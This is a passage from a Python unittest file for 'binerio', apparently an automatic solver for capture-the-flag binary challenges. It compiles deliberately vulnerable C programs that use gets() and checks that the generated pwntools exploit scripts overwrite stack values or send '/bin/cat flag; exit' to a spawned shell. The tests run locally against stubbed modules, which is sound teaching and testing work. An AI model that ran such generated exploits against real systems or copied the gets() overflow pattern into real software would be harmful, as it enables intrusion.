                '#include <stdio.h>\n'
                'void challenge(void){ volatile int key=0; char input[32]; '
                'gets(input); if(key==0xcafebabe) puts("FLAG{data-overwrite}"); }\n'
                'int main(void){ challenge(); return 0; }\n'
            )
            _, generated, offset, value, strategy = binerio.solve_target(str(source), str(output))
            self.assertEqual(offset, 44)
            self.assertEqual(value, 0xcafebabe)
            self.assertIn("stack-value overwrite candidate", strategy)
            script = generated.read_text()
            ast.parse(script)
            self.assertIn("p32(VALUE)", script)
            fake_pwn = Path(temp) / "pwn.py"
            fake_pwn.write_text('''import struct, subprocess, sys, types\ncontext = types.SimpleNamespace()\ndef p32(value): return struct.pack("<I", value)\nclass Tube:\n    def __init__(self, path): self.path = path; self.output = b""\n    def send(self, data): self.output = subprocess.run(["stdbuf", "-o0", self.path], input=data, stdout=subprocess.PIPE, stderr=subprocess.STDOUT).stdout\n    def interactive(self): sys.stdout.buffer.write(self.output)\ndef process(path): return Tube(path)\ndef remote(host, port): raise RuntimeError("network disabled in this test")\n''')
            env = os.environ.copy()
            env["PYTHONPATH"] = str(Path(temp))
            run = subprocess.run([sys.executable, str(generated)], env=env, capture_output=True, timeout=5)
            self.assertEqual(run.returncode, 0, run.stderr)
            self.assertIn(b"FLAG{data-overwrite}", run.stdout)
            if importlib.util.find_spec("pwn"):
                real_run = subprocess.run([sys.executable, str(generated)], cwd=temp, capture_output=True, timeout=8)
                self.assertEqual(real_run.returncode, 0, real_run.stderr)
                self.assertIn(b"FLAG{data-overwrite}", real_run.stdout)

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires gcc and binutils")
    def test_shell_success_branch_gets_flag_read_command(self):
        import ast
        with tempfile.TemporaryDirectory() as temp:
            source = Path(temp) / "shell_key.c"
            output = Path(temp) / "shell-exploit.py"
            source.write_text(
                '#include <stdlib.h>\n'
                'void challenge(void){ volatile int key=0; char input[32]; gets(input); '
                'if(key==0xcafebabe) system("/bin/sh"); }\n'
                'int main(void){ challenge(); return 0; }\n'
            )
            _, generated, offset, value, strategy = binerio.solve_target(str(source), str(output))
            self.assertEqual((offset, value), (44, 0xcafebabe))
            self.assertIn("shell flag-read command", strategy)
            script = generated.read_text()
            ast.parse(script)
            self.assertIn("AUTO_SHELL_COMMAND = b'/bin/cat flag; exit'", script)
            self.assertIn("io.sendline(AUTO_SHELL_COMMAND)", script)
            (Path(temp) / "flag").write_text("FLAG{shell-auto-read}\n")
            fake_pwn = Path(temp) / "pwn.py"
            fake_pwn.write_text('''import struct, subprocess, types\ncontext = types.SimpleNamespace()\ndef p32(value): return struct.pack("<I", value)\nclass Tube:\n    def __init__(self, path): self.proc = subprocess.Popen([path], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)\n    def send(self, data): self.proc.stdin.write(data); self.proc.stdin.flush()\n    def sendline(self, data): self.proc.stdin.write(data + b"\\n"); self.proc.stdin.flush()\n    def recvall(self, timeout=None): return self.proc.communicate(timeout=timeout)[0]\n    def interactive(self): pass\ndef process(path): return Tube(path)\ndef remote(host, port): raise RuntimeError("network disabled in this test")\n''')
            env = os.environ.copy()
            env["PYTHONPATH"] = str(Path(temp))
            run = subprocess.run([sys.executable, str(generated)], env=env, cwd=temp, capture_output=True, timeout=8)
            self.assertEqual(run.returncode, 0, run.stderr)
            self.assertIn(b"FLAG{shell-auto-read}", run.stdout)

    @unittest.skipUnless(shutil.which("as") and shutil.which("ld") and shutil.which("readelf") and shutil.which("objdump"), "requires binutils")
    def test_i386_argument_overwrite_offset_is_parsed(self):
        import ast
        with tempfile.TemporaryDirectory() as temp:
            assembly = Path(temp) / "legacy.s"
            obj = Path(temp) / "legacy.o"
            binary = Path(temp) / "legacy"
            assembly.write_text(
                '.section .text\n.globl _start\n_start:\n    call challenge\n'
                '    mov $1, %eax\n    xor %ebx, %ebx\n    int $0x80\n'
                'challenge:\n    push %ebp\n    mov %esp, %ebp\n    sub $0x30, %esp\n'
                '    lea -0x2c(%ebp), %eax\n    push %eax\n    call gets\n'
                '    add $4, %esp\n    cmpl $0xcafebabe, 8(%ebp)\n'
                '    jne 1f\n    nop\n1:\n    leave\n    ret\ngets:\n    ret\n'
            )
            subprocess.run(["as", "--32", "-o", str(obj), str(assembly)], check=True, capture_output=True)
            subprocess.run(["ld", "-m", "elf_i386", "-o", str(binary), str(obj)], check=True, capture_output=True)
            offset, value, width, function, arch = binerio.find_stack_value_overwrite(binary)
            self.assertEqual((offset, value, width, function, arch), (52, 0xcafebabe, 4, "challenge", "i386"))
            script = binerio.stack_value_exploit_script(binary, offset, value, width, arch, "", 0)
            ast.parse(script)
            self.assertIn("p32(VALUE)", script)

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires gcc and binutils")
    def test_x64_by_value_argument_layout_is_not_guessed(self):
        with tempfile.TemporaryDirectory() as temp:
            source = Path(temp) / "bof_key.c"
            output = Path(temp) / "exploit.py"
            source.write_text(
                '#include <stdio.h>\n'
                'void check(int key){ char input[32]; gets(input); '
                'if(key == 0xcafebabe) puts("FLAG{neighbor-overwrite}"); }\n'
                'int main(void){ check(0xdeadbeef); return 0; }\n'
            )
            # This x86-64 by-value parameter is not laid out above the buffer
            # like the classic i386 challenge; do not guess a fake positive offset.
            with self.assertRaises(RuntimeError):
                binerio.solve_target(str(source), str(output))
            self.assertFalse(output.exists())

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf") and shutil.which("objdump") and shutil.which("nm"), "requires gcc and binutils")
    def test_canary_is_detected_and_simple_ret2win_refused(self):
        with tempfile.TemporaryDirectory() as temp:
            source = Path(temp) / "canary.c"
            binary = Path(temp) / "canary"
            source.write_text(
                '#include <stdio.h>\n'
                'void win(void){ puts("FLAG{canary}"); }\n'
                'int main(void){ char input[32]; gets(input); return 0; }\n'
            )
            subprocess.run([
                "gcc", "-O0", "-no-pie", "-fstack-protector-all", "-o", str(binary), str(source)
            ], check=True, capture_output=True)
            info, _ = binerio.analyze(binary)
            self.assertTrue(info["canary"])
            self.assertEqual(info["nx"], "NX: enabled")
            with self.assertRaisesRegex(RuntimeError, "stack canary detected"):
                binerio.find_ret2win(binary)

    @unittest.skipUnless(shutil.which("gcc") and shutil.which("readelf"), "requires gcc and binutils")
    def test_analyze_compiled_local_elf(self):
        with tempfile.TemporaryDirectory() as temp:
            source = Path(temp) / "demo.c"
            binary = Path(temp) / "demo"
            source.write_text("#include <stdio.h>\nint main(void){ puts(\"training\"); return 0; }\n")
            subprocess.run(["gcc", "-no-pie", "-o", str(binary), str(source)], check=True, capture_output=True)
            info, vulns = binerio.analyze(binary)
            self.assertIn("x86-64", info["arch"].lower())
            self.assertFalse(info["pie"])
            self.assertEqual(info["nx"], "NX: enabled")
            self.assertIn("puts", info["imports"])
            self.assertTrue(any("puts" in item for item in vulns))


if __name__ == "__main__":
    unittest.main()
